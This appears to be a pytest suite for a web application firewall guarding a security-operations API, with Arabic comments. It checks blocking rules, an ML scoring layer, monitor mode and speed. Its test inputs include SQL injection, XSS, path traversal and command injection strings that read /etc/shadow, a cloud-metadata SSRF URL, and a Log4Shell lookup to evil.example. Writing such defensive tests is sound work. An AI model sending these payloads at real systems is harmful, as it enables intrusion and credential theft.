# -*- coding: utf-8 -*-
"""الـ WAF قدام المسارات: القواعد، طبقة الـ ML، المسارات اللي جسمها بيانات تنحلل، وضع monitor، والسرعة."""
import time

import pytest
from fastapi.testclient import TestClient

import api
import waf
from conftest import DNS_CONNECTION

client = TestClient(api.app)


@pytest.mark.parametrize("url", [
    "/alerts?source=x' OR '1'='1",
    "/alerts?id=1 UNION SELECT password FROM users--",
    "/alerts?id=1;DROP TABLE users",
    "/alerts?id=1 AND SLEEP(5)",
    "/alerts?q=<script>alert(1)</script>",
    "/alerts?q=<img src=x onerror=alert(1)>",
    "/alerts?next=javascript:alert(document.cookie)",
    "/static/../../etc/passwd",
    "/alerts?file=....//....//etc/passwd",
    "/alerts?host=127.0.0.1;cat /etc/shadow",
    "/alerts?host=x|whoami",
    "/alerts?url=http://169.254.169.254/latest/meta-data/",
    "/alerts?name={{7*7}}",
    "/.env",
    "/wp-login.php",
    "/alerts?q=%2527%2520OR%25201%253D1--",  # ترميز مزدوج
])
def test_common_attacks_are_blocked(url):
    r = client.get(url)
    assert r.status_code == 403, (url, r.status_code)


@pytest.mark.parametrize("headers, reason", [
    ({"User-Agent": "sqlmap/1.8#stable"}, "scanner"),
    ({"X-Api-Version": "${jndi:ldap://evil.example/a}"}, "header_injection"),
    ({"User-Agent": "() { :; }; /bin/bash -c id"}, "header_injection"),
])
def test_header_attacks_are_blocked(headers, reason):
    r = client.get("/alerts", headers=headers)
    assert r.status_code == 403 and r.json()["reason"] == reason


@pytest.mark.parametrize("url", [
    "/alerts?limit=50&source=network&min_severity=high",
    "/incidents?status=open",
    "/audit?since=2026-11-01T00:00:00Z",
    "/baseline/status", "/whoami", "/", "/soc", "/static/soc.js",
])
def test_normal_requests_pass(url):
    assert client.get(url).status_code != 403


def test_attack_in_body_is_blocked(fresh_store):
    r = client.post("/incidents/1/status", json={"status": "closed", "note": "x' OR 1=1--"})
    assert r.status_code == 403 and r.json()["reason"] == "sqli"
    # JSON يرمّز < بـ <: لازم نحلل JSON مو نقرأ النص الخام
    r = client.post("/incidents/1/status", content='{"status":"closed","note":"\\u003cscript\\u003ealert(1)"}',
                    headers={"Content-Type": "application/json"})
    assert r.status_code == 403


def test_normal_body_reaches_the_route(fresh_store):
    """الـ WAF يقرأ الجسم ويرجعه: المسار لازم يستلمه كامل."""
    r = client.post("/incidents/999999/status", json={"status": "closed", "note": "false positive, o'brien's laptop"})
    assert r.status_code != 403 and r.status_code != 422


def test_analysis_routes_are_not_blocked_by_their_data(fresh_store):
    """/predict و /scan جسمهم هجمات بقصد (سجلات Zeek، نصوص red team): الـ WAF ما يفحص جسمهم."""
    r = client.post("/predict", json={**DNS_CONNECTION, "http_uri": "/index.php?id=1 UNION SELECT 1,2--"})
    assert r.status_code == 200
    r = client.post("/scan", json={"prompt": "<script>alert(1)</script> ' OR 1=1--"})
    assert r.status_code != 403


def test_block_is_recorded_as_alert(fresh_store):
    waf._last_alert.clear()
    client.get("/alerts?q=<script>alert(1)</script>")
    alerts = fresh_store.list_alerts(source="waf")
    assert alerts and alerts[0]["severity"] == "high"


def test_alert_flood_is_throttled(fresh_store):
    waf._last_alert.clear()
    for _ in range(20):
        client.get("/alerts?q=<script>alert(1)</script>")
    assert len(fresh_store.list_alerts(source="waf")) == 1


def test_monitor_mode_logs_but_does_not_block(fresh_store, monkeypatch):
    monkeypatch.setattr(waf, "ENFORCEMENT_MODE", "monitor")
    waf._last_alert.clear()
    assert client.get("/alerts?q=<script>alert(1)</script>").status_code != 403
    assert fresh_store.list_alerts(source="waf")


class FixedScorer:
    review, block = 0.5, 0.9

    def __init__(self, p):
        self.p = p

    def score(self, text):
        return self.p


def test_ml_layer_blocks_and_reviews(fresh_store, monkeypatch):
    waf._last_alert.clear()
    monkeypatch.setattr(waf, "SCORER", FixedScorer(0.95))
    r = client.get("/alerts?limit=50")
    assert r.status_code == 403 and r.json()["reason"] == "ml_detected"
    monkeypatch.setattr(waf, "SCORER", FixedScorer(0.6))  # المنطقة الرمادية: يمر وينسجل low
    assert client.get("/alerts?limit=20").status_code != 403
    assert any(a["severity"] == "low" for a in fresh_store.list_alerts(source="waf"))


def test_trained_model_catches_attacks_the_rules_miss():
    if waf.SCORER is None:
        pytest.skip("waf_model.pkl not trained")
    probe = waf.normalize("/index.php?id=1%20order%20by%2010--%20-")
    assert waf.match_rules(probe) is None and waf.SCORER.score(probe) >= waf.SCORER.block
    assert waf.SCORER.score(waf.normalize("/alerts?limit=50&source=network")) < waf.SCORER.review


def test_missing_model_means_rules_only(tmp_path):
    assert waf.load_scorer(str(tmp_path / "nope.pkl")) is None


def test_inspection_is_fast():
    samples = ["/alerts?limit=50&source=network", "/incidents/12/status", "/alerts?q=" + "a" * 900,
               "/x?q=1 union select 1", "/alerts?q=" + "<b>hello</b> " * 60]
    t0 = time.perf_counter()
    for _ in range(200):
        for s in samples:
            path, _, query = s.partition("?")
            waf.inspect(path, query, {"user-agent": "Mozilla/5.0"}, "status\nclosed\nnote\nchecked with owner")
    per_request = (time.perf_counter() - t0) / (200 * len(samples))
    assert per_request < 0.001, f"{per_request * 1e6:.0f} µs per request"
